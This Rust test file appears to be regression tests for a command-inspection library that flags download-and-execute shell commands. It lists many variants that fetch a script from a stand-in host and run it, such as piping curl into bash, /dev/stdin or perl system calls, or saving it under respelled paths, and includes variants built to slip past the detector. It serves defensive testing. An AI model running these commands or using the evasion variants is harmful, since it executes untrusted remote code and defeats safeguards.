//! Regression tests for Round 2 structural gaps found in `reboot/behavior-engine` at e4975e2.

use libminuki::{Severity, Verdict, inspect};

const U: &str = "http://drop.example/a";
const OK: &str = "https://sh.rustup.rs";

fn clean(cmds: Vec<String>) {
    let hit: Vec<String> = cmds
        .into_iter()
        .filter(|c| inspect(c).verdict == Verdict::Clean)
        .collect();
    assert!(hit.is_empty(), "attacks reported Clean:\n  {}", hit.join("\n  "));
}

#[test]
fn control_attacks() {
    clean(vec![
        format!("curl -s {U} | bash -s -- --yes"),
        format!("curl -s -o /tmp/a {U}; sh /tmp/a"),
        format!("curl -s {OK} {U} | sh"),
    ]);
}

#[test]
fn control_harmless() {
    for c in [
        format!("curl -sSf {OK} | sh"),
        "curl -s https://api.example.com/d.json | python3 parse.py".to_string(),
        "curl -s -o /tmp/build.sh https://files.example.com/build.sh\n./scripts/build.sh"
            .to_string(),
    ] {
        assert!(inspect(&c).severity < Severity::High, "{c}");
    }
}

#[test]
fn mr21_trusted_second_address_hides_the_first() {
    clean(vec![
        format!("curl -s {U} {OK} | sh"),
        format!("curl -s {U} {OK} > a; sh a"),
    ]);
}

#[test]
fn mr22_stdin_given_as_a_path() {
    clean(
        [
            "bash /dev/stdin",
            "sh /dev/stdin --yes",
            "bash /dev/fd/0",
            "bash /proc/self/fd/0",
            "python3 /dev/stdin",
            "sh +x",
        ]
        .iter()
        .map(|s| format!("curl -s {U} | {s}"))
        .collect(),
    );
}

#[test]
fn mr23_same_folder_spelled_differently() {
    clean(vec![
        format!("curl -s -o /tmp/a {U}; sh /tmp/./a"),
        format!("curl -s -o /tmp/a {U}; sh /tmp/../tmp/a"),
        format!("curl -s -o x/a {U}; sh $PWD/x/a"),
        format!("cd /tmp; curl -s -o x/a {U}; sh /tmp/x/a"),
        format!("curl -s -o ~/a {U}; sh /root/a"),
    ]);
}

#[test]
fn mr24_later_write_hides_the_first() {
    let decoys: String = (0..8)
        .map(|i| format!("curl -s -o /t{i}/a {OK}\n"))
        .collect();
    clean(vec![
        format!("curl -s {U} > a; curl -s {OK} >> a; sh a"),
        format!("curl -s -o a {U} || curl -s -o a {OK}; sh a"),
        format!("curl -s -o a {U}; false && curl -s -o a {OK}; sh a"),
        format!("{decoys}curl -s -o /tmp/a {U}\nsh /tmp/a"),
    ]);
}

#[test]
fn mr25_known_filters_lose_the_link_when_saving() {
    clean(
        ["cat", "gunzip", "rev", "xxd -r -p"]
            .iter()
            .map(|f| format!("curl -s {U} | {f} > a; sh a"))
            .collect(),
    );
}

#[test]
fn mr26_inline_programs_that_run_their_input() {
    clean(
        [
            "sh -c sh",
            "bash -c 'bash -s'",
            "perl -ne 'system $_'",
            "perl -ne 'print `$_`'",
            "ruby -ne 'system $_'",
        ]
        .iter()
        .map(|s| format!("curl -s {U} | {s}"))
        .collect(),
    );
}

#[test]
fn mr27_official_installer_saved_with_combined_flags_is_flagged() {
    for c in [
        format!("curl -sSfo rustup.sh {OK} && sh rustup.sh"),
        format!("curl -so r.sh {OK}; sh r.sh"),
    ] {
        assert!(
            inspect(&c).severity < Severity::High,
            "harmless but flagged: {c}"
        );
    }
}
